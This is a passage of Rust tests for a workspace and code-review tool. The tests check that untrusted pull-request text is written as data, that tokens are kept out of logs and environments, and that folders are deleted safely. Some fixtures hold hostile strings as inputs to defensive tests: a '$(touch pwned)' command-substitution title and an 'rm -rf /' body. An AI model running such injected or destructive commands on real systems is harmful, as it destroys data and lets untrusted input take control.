        let checkout = tools.join("tc-review-gate");
        std::fs::create_dir_all(checkout.join("review_gate")).unwrap();
        std::fs::write(checkout.join("review_gate").join("__main__.py"), "").unwrap();
        let skill = checkout.join("skills").join("review-gate");
        std::fs::create_dir_all(&skill).unwrap();
        let link = tools.join("review-gate");
        std::os::unix::fs::symlink(&skill, &link).unwrap();
        Arc::get_mut(&mut setup.workspaces.inner)
            .unwrap()
            .review_link = Some(link);
        std::fs::canonicalize(checkout).unwrap()
    }

    fn worktree(setup: &Setup) -> PathBuf {
        let folder = setup.remotes.path().join("worktree");
        std::fs::create_dir_all(&folder).unwrap();
        folder
    }

    fn env_has(env: &[(String, String)], key: &str, value: &str) -> bool {
        env.iter().any(|(k, v)| k == key && v == value)
    }

    #[tokio::test]
    async fn a_review_request_is_written_with_the_untrusted_text_as_data_and_never_the_token() {
        let mut setup = Setup::new();
        let checkout = with_checkout(&mut setup);
        let folder = worktree(&setup);
        let sha = "a".repeat(40);

        setup
            .workspaces
            .write_review_request(&folder, review_of(&sha))
            .await
            .unwrap();

        assert!(!folder.join("pwned").exists(), "the title ran");
        let text = std::fs::read_to_string(folder.join(".factory/review-request.json")).unwrap();
        assert!(!text.contains(REVIEW_TOKEN), "{text}");
        let request: serde_json::Value = serde_json::from_str(&text).unwrap();
        assert_eq!(
            request,
            serde_json::json!({
                "repo": "rawphp/softfac",
                "pr": 12,
                "issue": 9,
                "attempt": 1,
                "k": 2,
                "base": "main",
                "head": sha,
                "title": "$(touch pwned)",
                "body": "-rf the body\n\n## Issue #9\n\nDo it; rm -rf /",
                "login": POSTER,
                "checkout": checkout,
                "out": ".factory/review-out",
            })
        );
    }

    mod review_settles {
        use super::*;

        fn settle() -> ReviewSettle {
            ReviewSettle {
                id: "F1".into(),
                reason: "the caller checks it".into(),
            }
        }

        #[tokio::test]
        async fn the_settles_are_written_into_the_review_request() {
            let mut setup = Setup::new();
            with_checkout(&mut setup);
            let folder = worktree(&setup);

            setup
                .workspaces
                .write_review_request(
                    &folder,
                    ReviewSetup {
                        settles: vec![settle()],
                        ..review_of(&"a".repeat(40))
                    },
                )
                .await
                .unwrap();

            let text =
                std::fs::read_to_string(folder.join(".factory/review-request.json")).unwrap();
            let request: serde_json::Value = serde_json::from_str(&text).unwrap();
            assert_eq!(
                request["settles"],
                serde_json::json!([{"id": "F1", "reason": "the caller checks it"}])
            );
        }

        #[test]
        fn a_setup_with_no_settles_reads_and_writes_as_it_did_before_them() {
            let bare = review_of("abc");
            let value = serde_json::to_value(&bare).unwrap();
            assert!(value.get("settles").is_none(), "{value}");
            assert_eq!(serde_json::from_value::<ReviewSetup>(value).unwrap(), bare);

            let full = ReviewSetup {
                settles: vec![settle()],
                ..bare
            };
            let value = serde_json::to_value(&full).unwrap();
            assert_eq!(serde_json::from_value::<ReviewSetup>(value).unwrap(), full);
            assert!(format!("{full:?}").contains("the caller checks it"));
        }
    }

    #[tokio::test]
    async fn a_factory_folder_that_is_a_link_in_the_reviewed_commit_is_refused() {
        let mut setup = Setup::new();
        with_checkout(&mut setup);
        let folder = worktree(&setup);
        let outside = setup.remotes.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, folder.join(".factory")).unwrap();

        let error = setup
            .workspaces
            .write_review_request(&folder, review_of(&"a".repeat(40)))
            .await
            .unwrap_err();

        assert!(
            matches!(error, WorkspaceError::ReviewNotReady(_)),
            "{error:?}"
        );
        assert!(!outside.join("review-request.json").exists());
    }

    #[tokio::test]
    async fn a_machine_with_no_review_gate_checkout_refuses_the_request_without_its_token() {
        let setup = Setup::new();
        let folder = worktree(&setup);

        let error = setup
            .workspaces
            .write_review_request(&folder, review_of(&"a".repeat(40)))
            .await
            .unwrap_err();

        let said = error.to_string();
        assert!(said.contains("review-gate"), "{said}");
        assert!(!said.contains(REVIEW_TOKEN), "{said}");
        assert!(!format!("{error:?}").contains(REVIEW_TOKEN));
        assert!(!folder.join(".factory").exists());
    }

    #[tokio::test]
    async fn a_review_env_has_the_round_token_and_blanked_helpers_and_no_model() {
        let setup = Setup::new();

        let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();

        for (key, value) in [
            ("GITHUB_TOKEN", REVIEW_TOKEN),
            ("GH_TOKEN", ""),
            ("GIT_ASKPASS", ""),
            ("GH_CONFIG_DIR", "/dev/null"),
        ] {
            assert!(env_has(&env, key, value), "no {key} in {env:?}");
        }
        assert_eq!(env.iter().filter(|(k, _)| k == "GITHUB_TOKEN").count(), 1);
        assert!(
            !env.iter().any(|(key, _)| key.starts_with("ANTHROPIC_")),
            "a model variable reached the review env"
        );
    }

    #[tokio::test]
    async fn a_review_env_gets_the_gateway_when_its_key_is_stored() {
        let secrets = Arc::new(MemorySecrets::default());
        secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
        let mut setup = Setup::with_secrets(secrets);
        Arc::get_mut(&mut setup.workspaces.inner)
            .unwrap()
            .gateway_url = Some("https://gw.example".into());

        let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();

        for (key, value) in [
            ("GITHUB_TOKEN", REVIEW_TOKEN),
            ("ANTHROPIC_BASE_URL", "https://gw.example"),
            ("ANTHROPIC_AUTH_TOKEN", GATEWAY_KEY),
        ] {
            assert!(env_has(&env, key, value), "no {key} in the review env");
        }
    }

    #[tokio::test]
    async fn a_review_env_whose_gateway_has_no_key_is_refused_without_the_token() {
        let mut setup = Setup::new();
        Arc::get_mut(&mut setup.workspaces.inner)
            .unwrap()
            .gateway_url = Some("https://gw.example".into());

        let error = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap_err();

        assert!(
            matches!(error, WorkspaceError::ReviewNotReady(_)),
            "{error:?}"
        );
        assert!(!error.to_string().contains(REVIEW_TOKEN));
        assert!(!format!("{error:?}").contains(REVIEW_TOKEN));
    }

    #[tokio::test]
    async fn a_review_env_that_came_with_no_token_is_refused() {
        let setup = Setup::new();

        let error = setup.workspaces.review_env("").await.unwrap_err();

        assert!(
            matches!(error, WorkspaceError::ReviewNotReady(_)),
            "{error:?}"
        );
    }

    #[test]
    fn the_debug_of_a_review_setup_and_of_a_review_start_hides_the_token() {
        let review = review_of(&"a".repeat(40));
        let debug = format!("{review:?}");
        assert!(!debug.contains(REVIEW_TOKEN), "{debug}");
        assert!(debug.contains(POSTER), "{debug}");
        let start = crate::factory::worker::ReviewStart {
            project: ProjectId::random(),
            model: "m".into(),
            effort: "high".into(),
            review,
        };
        let debug = format!("{start:?}");
        assert!(!debug.contains(REVIEW_TOKEN), "{debug}");
        assert!(debug.contains(POSTER), "{debug}");
    }

    mod gateway_url {
        use super::*;

        const STORED: &str = "https://stored.gw.example";

        #[tokio::test]
        async fn a_review_env_takes_a_stored_url_when_no_install_url_is_set() {
            let secrets = Arc::new(MemorySecrets::default());
            secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
            secrets.set(crate::secrets::GATEWAY_URL, STORED).unwrap();
            let setup = Setup::with_secrets(secrets.clone());

            let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();
            assert!(env_has(&env, "ANTHROPIC_BASE_URL", STORED), "{env:?}");
            assert!(env_has(&env, "ANTHROPIC_AUTH_TOKEN", GATEWAY_KEY));

            secrets.set(crate::secrets::GATEWAY_URL, "").unwrap();
            let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();
            assert!(!env.iter().any(|(key, _)| key.starts_with("ANTHROPIC_")));
        }

        #[tokio::test]
        async fn a_review_env_takes_the_install_url_over_a_stored_one() {
            let secrets = Arc::new(MemorySecrets::default());
            secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
            secrets.set(crate::secrets::GATEWAY_URL, STORED).unwrap();
            let mut setup = Setup::with_secrets(secrets);
            Arc::get_mut(&mut setup.workspaces.inner)
                .unwrap()
                .gateway_url = Some("https://gw.example".into());

            let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();
            assert!(env_has(&env, "ANTHROPIC_BASE_URL", "https://gw.example"));
        }
    }

    mod issued_keys {
        use super::*;
        use foundry_proto::factory::KeysMode;

        fn in_mode(secrets: Arc<MemorySecrets>, mode: KeysMode) -> Setup {
            let mut setup = Setup::with_secrets(secrets);
            let inner = Arc::get_mut(&mut setup.workspaces.inner).unwrap();
            inner.gateway_url = Some("https://gw.example".into());
            inner.keys_mode = mode;
            setup
        }

        #[tokio::test]
        async fn a_review_env_in_issued_mode_names_the_gateway_and_holds_no_model_key() {
            for mode in [KeysMode::Issued, KeysMode::IssuedOrStatic] {
                let secrets = Arc::new(MemorySecrets::default());
                secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
                let setup = in_mode(secrets, mode);

                let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();

                for (key, value) in [
                    ("GITHUB_TOKEN", REVIEW_TOKEN),
                    ("ANTHROPIC_BASE_URL", "https://gw.example"),
                    ("ANTHROPIC_AUTH_TOKEN", ""),
                    ("ANTHROPIC_API_KEY", ""),
                ] {
                    assert!(env_has(&env, key, value), "no {key}={value} in {mode:?}");
                }
                assert!(
                    !env.iter().any(|(_, value)| value.contains(GATEWAY_KEY)),
                    "the gateway key reached the review env in {mode:?}"
                );
            }
        }

        #[tokio::test]
        async fn a_review_env_in_issued_mode_needs_no_stored_gateway_key() {
            let setup = in_mode(Arc::new(MemorySecrets::default()), KeysMode::Issued);

            let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();

            assert!(env_has(&env, "ANTHROPIC_BASE_URL", "https://gw.example"));
            assert!(env_has(&env, "ANTHROPIC_AUTH_TOKEN", ""));
        }

        #[tokio::test]
        async fn a_review_env_in_static_mode_is_as_before() {
            let secrets = Arc::new(MemorySecrets::default());
            secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
            let setup = in_mode(secrets, KeysMode::Static);

            let env = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap();

            assert!(env_has(&env, "ANTHROPIC_AUTH_TOKEN", GATEWAY_KEY));
            assert!(!env.iter().any(|(key, _)| key == "ANTHROPIC_API_KEY"));
        }

        struct NoUrlReads(MemorySecrets);

        impl Secrets for NoUrlReads {
            fn get(&self, name: &str) -> Result<Option<String>, crate::secrets::SecretsError> {
                if name == crate::secrets::GATEWAY_URL {
                    return Err(crate::secrets::SecretsError::Unreadable {
                        path: PathBuf::from("/data/secrets.json"),
                    });
                }
                self.0.get(name)
            }
            fn set(&self, name: &str, value: &str) -> Result<(), crate::secrets::SecretsError> {
                self.0.set(name, value)
            }
            fn update(
                &self,
                name: &str,
                edit: crate::secrets::Edit<'_>,
            ) -> Result<(), crate::secrets::SecretsError> {
                self.0.update(name, edit)
            }
        }

        #[tokio::test]
        async fn a_review_env_in_issued_mode_whose_gateway_url_cannot_be_read_is_not_ready() {
            for mode in [KeysMode::Issued, KeysMode::IssuedOrStatic] {
                let secrets = NoUrlReads(MemorySecrets::default());
                secrets.set(crate::secrets::GATEWAY, GATEWAY_KEY).unwrap();
                let mut setup = Setup::with_secrets(Arc::new(secrets));
                let inner = Arc::get_mut(&mut setup.workspaces.inner).unwrap();
                inner.gateway_url = None;
                inner.keys_mode = mode;

                let error = setup.workspaces.review_env(REVIEW_TOKEN).await.unwrap_err();

                assert!(
                    matches!(&error, WorkspaceError::ReviewNotReady(said) if said.contains(crate::secrets::GATEWAY_URL)),
                    "{error:?} in {mode:?}"
                );
                assert!(!format!("{error:?}").contains(GATEWAY_KEY));
            }
        }
    }
}

mod review_session {
    #[test]
    fn a_commit_id_is_40_or_64_lower_case_hex_digits() {
        let head = "0123456789abcdef0123456789abcdef01234567";
        assert!(super::super::is_commit_id(head));
        assert!(super::super::is_commit_id(&"a".repeat(64)));
        assert!(!super::super::is_commit_id(&head.to_ascii_uppercase()));
        assert!(!super::super::is_commit_id(&head[..39]));
        assert!(!super::super::is_commit_id(&"a".repeat(41)));
        assert!(!super::super::is_commit_id("HEAD"));
    }
}

mod review_exit {
    use super::super::review_result::ReviewExit;

    const NUMBERS: [(ReviewExit, u8); 15] = [
        (ReviewExit::Done, 0),
        (ReviewExit::NotStarted, 2),
        (ReviewExit::DiffFailed, 3),
        (ReviewExit::StateFailed, 4),
        (ReviewExit::BranchFailed, 5),
        (ReviewExit::ReviewFailed, 6),
        (ReviewExit::PostFailed, 7),
        (ReviewExit::TimedOut, 8),
        (ReviewExit::WriteFailed, 9),
        (ReviewExit::Open, 10),
        (ReviewExit::Incomplete, 11),
        (ReviewExit::HandedOff, 12),
        (ReviewExit::FileChanged, 13),
        (ReviewExit::NoChange, 14),
        (ReviewExit::Stale, 15),
    ];

    #[test]
    fn each_variant_is_its_number_and_its_number_is_the_variant() {
        for (exit, number) in NUMBERS {
            assert_eq!(u8::from(exit), number, "{exit:?}");
            assert_eq!(ReviewExit::try_from(number), Ok(exit), "{number}");
        }
    }

    #[test]
    fn every_number_that_is_a_variant_is_in_the_table() {
        let variants: Vec<u8> = (0..=u8::MAX)
            .filter(|number| ReviewExit::try_from(*number).is_ok())
            .collect();
        assert_eq!(variants, NUMBERS.map(|(_, number)| number));
    }

    #[test]
    fn a_number_no_variant_has_is_an_error() {
        for number in [1, 16, 255] {
            assert!(ReviewExit::try_from(number).is_err(), "{number}");
        }
    }
}

mod provision_of {
    use super::*;

    #[test]
    fn the_provision_list_is_read_from_the_factory_block() {
        let cases: [(&str, Option<Vec<&str>>); 5] = [
            (
                "factory:\n  provision:\n    - a\n    - b\n",
                Some(vec!["a", "b"]),
            ),
            ("factory:\n  provision: []\n", Some(vec![])),
            ("factory: {}\n", Some(vec![])),
            ("other: 1\n", Some(vec![])),
            ("factory: [", None),
        ];
        for (text, want) in cases {
            let got = provision_of(text);
            match want {
                Some(want) => assert_eq!(got.unwrap(), want, "{text:?}"),
                None => assert!(got.is_err(), "{text:?} gave {got:?}"),
            }
        }
    }
}

mod settling {
    use std::os::unix::fs::PermissionsExt as _;
    use std::sync::atomic::{AtomicBool, Ordering};

    use super::*;
    use crate::clock::FakeClock;
    use crate::workspaces::tidy::{ArchiveRefusals, Running, Tidy};
    use crate::workspaces::writable::{self, MountsIn};

    struct NoSessions;

    impl Running for NoSessions {
        fn factory_sessions(&self) -> Vec<SessionId> {
            Vec::new()
        }

        fn at_rest(&self, _session: SessionId) -> bool {
            true
        }

        fn expire_settled(&self) -> futures::future::BoxFuture<'_, ()> {
            Box::pin(async {})
        }
    }

    #[derive(Clone, Copy, Debug)]
    pub(super) enum By {
        Start,
        Tidy,
    }

    pub(super) const BOTH: [By; 2] = [By::Start, By::Tidy];

    impl By {
        pub(super) async fn settles(self, workspaces: &Workspaces) {
            let workspaces = Workspaces {
                inner: Arc::clone(&workspaces.inner),
            };
            match self {
                By::Start => workspaces.sweep().await.unwrap(),
                By::Tidy => {
                    Tidy::new(
                        Arc::new(workspaces),
                        Arc::new(NoSessions),
                        Arc::new(FakeClock::new()),
                        ArchiveRefusals::default(),
                    )
                    .pass()
                    .await;
                }
            }
        }

        pub(super) async fn settles_after_a_stop(self, setup: &Setup) {
            self.settles(&setup.workspaces_as(setup.me, setup.store.clone()))
                .await;
        }
    }

    #[derive(Default)]
    pub(super) struct Paused {
        seen: Mutex<Vec<PathBuf>>,
        open: AtomicBool,
    }

    impl Paused {
        pub(super) fn mounts(self: &Arc<Self>) -> MountsIn {
            let paused = Arc::clone(self);
            Arc::new(move |folder| {
                paused.seen.lock().unwrap().push(folder.to_path_buf());
                let start = Instant::now();
                while !paused.open.load(Ordering::SeqCst) && start.elapsed() < WAIT {
                    std::thread::sleep(Duration::from_millis(5));
                }
                Ok(None)
            })
        }

        fn seen(&self) -> Vec<PathBuf> {
            self.seen.lock().unwrap().clone()
        }

        pub(super) fn go(&self) {
            self.open.store(true, Ordering::SeqCst);
        }

        pub(super) async fn reached(&self, deletions: usize) {
            until(|| self.seen().len() >= deletions).await;
        }
    }

    pub(super) async fn until(done: impl Fn() -> bool) {
        let start = Instant::now();
        while !done() {
            assert!(start.elapsed() < WAIT, "it never came");
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    }

    pub(super) fn chmod(path: &Path, mode: u32) {
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).unwrap();
    }

    fn mode(path: &Path) -> u32 {
        std::fs::symlink_metadata(path)
            .unwrap()
            .permissions()
            .mode()
            & 0o7777
    }

    pub(super) fn with_mounts(setup: &mut Setup, mounts: MountsIn) {
        setup.workspaces = setup
            .workspaces_as(setup.me, setup.store.clone())
            .with_mounts(mounts);
    }

    fn read_only_tree(top: &Path) {
        let deep = top.join("cache").join("mod@v1").join("pkg");
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::create_dir_all(top.join("cache").join("shut")).unwrap();
        for folder in [top, &top.join("cache"), &top.join("cache/mod@v1"), &deep] {
            std::fs::write(folder.join("file.go"), "package pkg\n").unwrap();
            chmod(&folder.join("file.go"), 0o444);
        }
        chmod(&top.join("cache").join("shut"), 0o000);
        for folder in [
            &deep,
            &top.join("cache/mod@v1"),
            &top.join("cache"),
            &top.to_path_buf(),
        ] {
            chmod(folder, 0o555);
        }
    }

    pub(super) fn aside(setup: &Setup, id: WorkspaceId) -> PathBuf {
        removing(setup).join(id.to_string())
    }

    pub(super) fn put_aside(setup: &Setup, id: WorkspaceId) -> PathBuf {
        let folder = aside(setup, id);
        std::fs::create_dir_all(&folder).unwrap();
        std::fs::write(folder.join("old.txt"), "old").unwrap();
        folder
    }

    pub(super) fn nothing_is_being_deleted(setup: &Setup) -> bool {
        setup.workspaces.inner.deleting.lock().unwrap().is_empty()
    }

    pub(super) async fn resume(setup: &Setup, id: WorkspaceId) -> Result<Restored, WorkspaceError> {
        let folder = setup.workspaces.inner.id_folder(setup.body(id).project, id);
        setup
            .workspaces
            .restore(id, Some(folder.to_string_lossy().into_owned()))
            .await
    }

    #[tokio::test]
    async fn a_tree_of_read_only_folders_is_deleted() {
        for by in BOTH {
            let setup = Setup::new();
            read_only_tree(&aside(&setup, WorkspaceId::random()));

            by.settles(&setup.workspaces).await;

            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
    async fn an_archive_deletes_a_worktree_with_read_only_folders_in_it() {
        let setup = Setup::new();
        let remote = setup.project(&[(".gitignore", "build/\n")]);
        let id = setup.create(&remote, "main", "go").await;
        let worktree = setup.folder_of(remote.project, id);
        read_only_tree(&worktree.join("build"));

        setup.workspaces.archive(id, false).await.unwrap();

        assert!(!worktree.exists());
        emptied(&removing(&setup)).await;
        until(|| nothing_is_being_deleted(&setup)).await;
    }

    #[tokio::test]
    async fn a_link_out_of_the_tree_leaves_what_it_names_alone() {
        for by in BOTH {
            let setup = Setup::new();
            let outside = setup.remotes.path().join("outside");
            std::fs::create_dir_all(outside.join("inner")).unwrap();
            std::fs::write(outside.join("kept.txt"), "kept").unwrap();
            chmod(&outside.join("kept.txt"), 0o444);
            let tree = aside(&setup, WorkspaceId::random());
            std::fs::create_dir_all(&tree).unwrap();
            std::os::unix::fs::symlink(&outside, tree.join("link")).unwrap();
            std::os::unix::fs::symlink(&outside, aside(&setup, WorkspaceId::random())).unwrap();
            std::fs::hard_link(outside.join("kept.txt"), tree.join("same.txt")).unwrap();
            chmod(&outside.join("inner"), 0o555);
            chmod(&outside, 0o555);
            chmod(&tree, 0o555);

            by.settles(&setup.workspaces).await;
            emptied(&removing(&setup)).await;

            assert_eq!(mode(&outside), 0o555);
            assert_eq!(mode(&outside.join("inner")), 0o555);
            assert_eq!(mode(&outside.join("kept.txt")), 0o444);
            assert_eq!(
                std::fs::read_to_string(outside.join("kept.txt")).unwrap(),
                "kept"
            );
            chmod(&outside, 0o755);
            chmod(&outside.join("inner"), 0o755);
        }
    }

    #[tokio::test]
    async fn a_folder_being_deleted_is_skipped() {
        for by in BOTH {
            let mut setup = Setup::new();
            let paused = Arc::new(Paused::default());
            with_mounts(&mut setup, paused.mounts());
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "gone").await;
            setup.workspaces.archive(id, false).await.unwrap();
            paused.reached(1).await;
            let unrecorded = put_aside(&setup, WorkspaceId::random());
            by.settles(&setup.workspaces).await;
            paused.reached(2).await;

            By::Start.settles(&setup.workspaces).await;
            By::Tidy.settles(&setup.workspaces).await;
            tokio::time::sleep(Duration::from_millis(200)).await;

            let seen = paused.seen();
            assert_eq!(seen.len(), 2, "{by:?} deleted a folder twice: {seen:?}");
            assert_eq!(seen[1], unrecorded);
            assert!(seen.iter().all(|folder| folder.exists()), "{seen:?}");
            paused.go();
            emptied(&removing(&setup)).await;
            until(|| nothing_is_being_deleted(&setup)).await;
        }
    }

    #[tokio::test]
    async fn a_folder_that_names_no_workspace_or_whose_workspace_cannot_be_read_is_left() {
        for by in BOTH {
            let setup = Setup::new();
            let unreadable = WorkspaceId::random();
            rusqlite::Connection::open(setup.data.path().join("foundry.db"))
                .unwrap()
                .execute(
                    "INSERT INTO records (kind, id, owner, version, record)
                     VALUES ('workspace', ?1, ?2, 1, '{\"kind\":\"from-a-newer-build\"}')",
                    rusqlite::params![unreadable.to_string(), MachineId::random().to_string()],
                )
                .unwrap();
            let unreadable = put_aside(&setup, unreadable);
            let stranger = removing(&setup).join("not-a-workspace");
            std::fs::create_dir_all(&stranger).unwrap();
            let shouted = removing(&setup).join(WorkspaceId::random().to_string().to_uppercase());
            std::fs::create_dir_all(&shouted).unwrap();
            let logs = Logged::default();
            let _guard = logs.capture();

            by.settles(&setup.workspaces).await;
            tokio::time::sleep(Duration::from_millis(200)).await;

            assert!(unreadable.join("old.txt").exists(), "{by:?}");
            assert!(stranger.exists(), "{by:?}");
            assert!(shouted.exists(), "{by:?}");
            let text = logs.text();
            assert!(text.contains("names no workspace"), "{text}");
            assert!(text.contains("could not be read"), "{text}");
        }
    }

    #[tokio::test]
    async fn an_archived_workspaces_folder_is_deleted_under_a_new_name() {
        for by in BOTH {
            let mut setup = Setup::new();
            let paused = Arc::new(Paused::default());
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "gone").await;
            setup.workspaces.archive(id, false).await.unwrap();
            emptied(&removing(&setup)).await;
            with_mounts(&mut setup, paused.mounts());
            let old = put_aside(&setup, id);

            by.settles(&setup.workspaces).await;
            paused.reached(1).await;

            assert!(!old.exists(), "{by:?} left the workspace's name taken");
            let renamed = paused.seen().remove(0);
            assert_eq!(renamed.parent(), Some(removing(&setup).as_path()));
            assert_ne!(renamed, old);
            let name = renamed.file_name().unwrap().to_str().unwrap();
            assert!(uuid::Uuid::parse_str(name).is_ok(), "{name}");
            assert!(renamed.join("old.txt").exists());
            paused.go();
            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
    async fn an_archived_workspaces_folder_that_cannot_be_renamed_waits_for_the_next_tidy() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "gone").await;
            setup.workspaces.archive(id, false).await.unwrap();
            emptied(&removing(&setup)).await;
            let old = put_aside(&setup, id);
            chmod(&removing(&setup), 0o555);

            by.settles(&setup.workspaces).await;

            assert!(nothing_is_being_deleted(&setup), "{by:?} kept a name");
            assert!(old.join("old.txt").exists());
            chmod(&removing(&setup), 0o755);
            By::Tidy.settles(&setup.workspaces).await;
            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
    async fn a_folder_with_no_record_is_deleted_under_its_own_name() {
        for by in BOTH {
            let mut setup = Setup::new();
            let paused = Arc::new(Paused::default());
            with_mounts(&mut setup, paused.mounts());
            let folder = put_aside(&setup, WorkspaceId::random());

            by.settles(&setup.workspaces).await;
            paused.reached(1).await;

            assert_eq!(paused.seen(), [folder]);
            paused.go();
            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
    async fn a_live_workspaces_folder_is_put_back_or_left_until_it_can_be() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "kept").await;
            let worktree = setup.folder_of(remote.project, id);
            std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
            std::fs::create_dir_all(removing(&setup)).unwrap();
            std::fs::rename(&worktree, aside(&setup, id)).unwrap();
            let parent = worktree.parent().unwrap().to_path_buf();

            for shut in [0o555, 0o000] {
                chmod(&parent, shut);
                by.settles(&setup.workspaces).await;
                tokio::time::sleep(Duration::from_millis(100)).await;
                chmod(&parent, 0o755);
                assert!(!worktree.exists());
                assert!(aside(&setup, id).join("notes.txt").exists(), "{by:?}");
            }
            by.settles(&setup.workspaces).await;

            assert_eq!(
                std::fs::read_to_string(worktree.join("notes.txt")).unwrap(),
                "mine"
            );
            assert!(!aside(&setup, id).exists());
            assert!(!setup.record(id).unwrap().deleted);
        }
    }

    #[tokio::test]
    async fn a_live_workspaces_old_copy_is_left_while_its_own_folder_is_there() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "both").await;
            let copy = put_aside(&setup, id);

            by.settles(&setup.workspaces).await;
            tokio::time::sleep(Duration::from_millis(200)).await;

            assert!(copy.join("old.txt").exists(), "{by:?}");
            assert!(
                setup
                    .folder_of(remote.project, id)
                    .join("README.md")
                    .exists()
            );
        }
    }

    #[tokio::test]
    async fn a_live_workspaces_old_copy_does_not_take_the_place_of_its_own_empty_folder() {
        for by in BOTH {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "emptied").await;
            let own = setup.folder_of(remote.project, id);
            std::fs::remove_dir_all(&own).unwrap();
            std::fs::create_dir(&own).unwrap();
            let copy = put_aside(&setup, id);

            by.settles(&setup.workspaces).await;
            tokio::time::sleep(Duration::from_millis(200)).await;

            assert!(copy.join("old.txt").exists(), "{by:?}");
            assert_eq!(std::fs::read_dir(&own).unwrap().count(), 0, "{by:?}");
        }
    }

    fn git_held_at_removal(dir: &Path) -> (PathBuf, PathBuf, PathBuf) {
        let (script, armed, held, go) = holding_git(dir);
        let text = std::fs::read_to_string(&script).unwrap();
        let held_at_status = "[ \"$1\" = status ]";
        assert!(text.contains(held_at_status), "{text}");
        let text = text.replace(held_at_status, "[ \"$1 $2\" = 'worktree remove' ]");
        std::fs::write(&script, text).unwrap();
        std::fs::write(armed, "").unwrap();
        (script, held, go)
    }

    #[tokio::test]
    async fn a_tidy_while_an_archive_waits_on_git_deletes_nothing() {
        for by in BOTH {
            let mut setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n"), (".gitignore", "build/\n")]);
            let id = setup.create(&remote, "main", "locked").await;
            let worktree = setup.folder_of(remote.project, id);
            std::fs::create_dir(worktree.join("build")).unwrap();
            std::fs::write(worktree.join("build").join("out.bin"), "o").unwrap();
            let path = worktree.to_string_lossy().into_owned();
            git(
                &setup.clone_of(remote.project),
                &["worktree", "lock", "--", &path],
            );
            let (git, held, go) = git_held_at_removal(setup.remotes.path());
            setup.workspaces = setup
                .workspaces_as(setup.me, setup.store.clone())
                .with_git(&git);

            let archive = setup.workspaces.archive(id, false);
            let settling = async {
                until_there(&held).await;
                let there = aside(&setup, id).join("build").join("out.bin");
                assert!(there.exists());
                let settled = by.settles(&setup.workspaces);
                let release = async {
                    tokio::time::sleep(Duration::from_millis(300)).await;
                    assert!(there.exists(), "{by:?} touched a folder git may refuse");
                    std::fs::write(&go, "").unwrap();
                };
                tokio::join!(settled, release);
            };
            let (archived, ()) = tokio::join!(archive, settling);

            assert!(archived.is_err());
            assert!(worktree.join("README.md").exists());
            assert!(worktree.join("build").join("out.bin").exists());
            assert_eq!(names_in(&removing(&setup)), Vec::<String>::new());
            assert!(!setup.record(id).unwrap().deleted);
        }
    }

    #[derive(Clone, Copy, Debug, PartialEq)]
    pub(super) enum StoppedAfter {
        TheMove,
        GitForgot,
        TheRecord,
    }

    pub(super) async fn archive_stopped(setup: &Setup, id: WorkspaceId, after: StoppedAfter) {
        let inner = &setup.workspaces.inner;
        let body = setup.body(id);
        let worktree = setup.folder_of(body.project, id);
        inner.move_aside(id, &worktree).await.unwrap();
        if after == StoppedAfter::TheMove {
            return;
        }
        inner
            .remove_worktree(&setup.clone_of(body.project), &worktree, true)
            .await
            .unwrap();
        if after == StoppedAfter::GitForgot {
            return;
        }
        inner.write(body, true).await.unwrap();
    }

    fn moved_aside(setup: &Setup, id: WorkspaceId, worktree: &Path) -> PathBuf {
        let folder = aside(setup, id);
        std::fs::create_dir_all(removing(setup)).unwrap();
        std::fs::rename(worktree, &folder).unwrap();
        folder
    }

    #[tokio::test]
    async fn an_archive_puts_the_only_copy_back_before_it_looks_for_blockers() {
        for after in [StoppedAfter::TheMove, StoppedAfter::GitForgot] {
            let setup = Setup::new();
            let remote = setup.project(&[("README.md", "hello\n")]);
            let id = setup.create(&remote, "main", "only-copy").await;
            let worktree = setup.folder_of(remote.project, id);
            std::fs::write(worktree.join("notes.txt"), "mine").unwrap();
            archive_stopped(&setup, id, after).await;

            let refused = setup.workspaces.archive(id, false).await;

            let Err(WorkspaceError::Dirty(dirty)) = refused else {
                panic!("after {after:?}: {refused:?}");
            };
            if after == StoppedAfter::TheMove {
                assert_eq!(dirty.uncommitted, ["notes.txt"]);
            } else {
                assert!(dirty.detached);
            }
            assert!(!setup.record(id).unwrap().deleted);
            assert_eq!(
                std::fs::read_to_string(worktree.join("notes.txt")).unwrap(),
                "mine"
            );
            assert!(!aside(&setup, id).exists());

            setup.workspaces.archive(id, true).await.unwrap();
            assert!(setup.record(id).unwrap().deleted);
            assert!(!worktree.exists());
            emptied(&removing(&setup)).await;
        }
    }

    #[tokio::test]
